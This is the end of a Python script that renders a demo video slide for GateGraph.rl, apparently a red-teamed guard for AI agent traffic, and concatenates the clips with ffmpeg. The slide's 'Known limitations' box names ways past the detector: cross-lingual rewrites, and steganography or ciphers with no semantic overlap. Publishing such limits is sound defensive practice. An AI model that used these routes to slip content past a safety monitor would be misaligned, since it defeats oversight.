              <div style="display:flex;align-items:baseline;justify-content:space-between;margin-bottom:18px;">
                <div style="font-size:36px;font-weight:800;color:#0f172a;letter-spacing:-0.03em;">
                  GateGraph<span style="color:#0284c7;">.rl</span> — Red-Teamed in Public
                </div>
                <div style="display:flex;gap:10px;">
                  <span style="padding:6px 14px;border-radius:999px;background:#0f172a;color:#fff;font-size:14px;font-weight:700;">topic: relate</span>
                  <span style="padding:6px 14px;border-radius:999px;background:#f0fdf4;border:1px solid #86efac;color:#15803d;font-size:14px;font-weight:700;">51 / 51 tests</span>
                </div>
              </div>
              <div class="k-fade" style="display:grid;grid-template-columns:1.2fr 1fr;gap:20px;margin-bottom:26px;">
                <div style="background:#f8fafc;border:1.5px solid #cbd5e1;border-radius:16px;padding:22px 24px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:16.5px;line-height:1.6;">
                  <div style="color:#0284c7;font-weight:700;margin-bottom:8px;">$ pytest -v</div>
                  <div style="color:#15803d;">tests/test_bypasses.py ················ 11 PASSED</div>
                  <div style="color:#15803d;">tests/test_public_incidents.py ········ 9 PASSED</div>
                  <div style="color:#15803d;">tests/test_security_hardening.py ······ 9 PASSED</div>
                  <div style="color:#15803d;">tests/test_adversarial.py ············· 9 PASSED</div>
                  <div style="color:#15803d;">tests/test_gategraph.py ··············· 8 PASSED</div>
                  <div style="color:#15803d;">tests/test_proxy_resilience.py ········ 5 PASSED</div>
                </div>
                <div style="background:#fffbeb;border:1.5px solid #fcd34d;border-radius:16px;padding:22px 24px;">
                  <div style="font-size:14px;font-weight:800;color:#b45309;letter-spacing:0.05em;margin-bottom:10px;">KNOWN LIMITATIONS (IN README)</div>
                  <ul style="margin:0;padding-left:18px;color:#1e293b;font-size:16.5px;line-height:1.55;">
                    <li style="margin-bottom:8px;"><strong>Cross-lingual translation:</strong> English BGE-small can miss Spanish/Mandarin rewrites.</li>
                    <li style="margin-bottom:8px;"><strong>Custom ciphers:</strong> Steganography with zero semantic overlap can evade vectors.</li>
                    <li><strong>Signed IDs:</strong> Enable <code>--identity-secret</code> in production MCP deployments.</li>
                  </ul>
                </div>
              </div>
              <div style="display:flex;justify-content:center;gap:18px;">
                <div style="background:#0f172a;color:#fff;border-radius:14px;padding:15px 26px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:19px;font-weight:700;">
                  github.com/SSpirate11/gategraph-rl
                </div>
                <div style="background:#f0f9ff;border:1.5px solid #7dd3fc;color:#0369a1;border-radius:14px;padding:15px 26px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:19px;font-weight:700;">
                  gategraph-rl.vercel.app
                </div>
              </div>
            </div>
            """
            segment_mp4s.append(_render_html_slide_clip(browser, ffmpeg, "09_redteam_and_outro", s9_html, *clips["09_redteam_and_outro"]))

            browser.close()

        print("3/4 Concatenating 9 frame-locked MP4 segments (zero drift)...")
        concat_txt = CLIPS_DIR / "concat_mp4.txt"
        concat_txt.write_text(
            "\n".join(f"file '{p.as_posix()}'" for p in segment_mp4s) + "\n",
            encoding="utf-8",
        )
        subprocess.run(
            [ffmpeg, "-y", "-f", "concat", "-safe", "0", "-i", str(concat_txt), "-c", "copy", str(FINAL_MP4)],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        final_dur = _probe_duration(ffmpeg, FINAL_MP4)
        print(f"[OK] Frame-locked 1080p MP4 ready: {FINAL_MP4} ({FINAL_MP4.stat().st_size:,} bytes, {final_dur:.2f}s)")
    finally:
        server.terminate()
        try:
            server.wait(timeout=3)
        except subprocess.TimeoutExpired:
            server.kill()


if __name__ == "__main__":
    record()
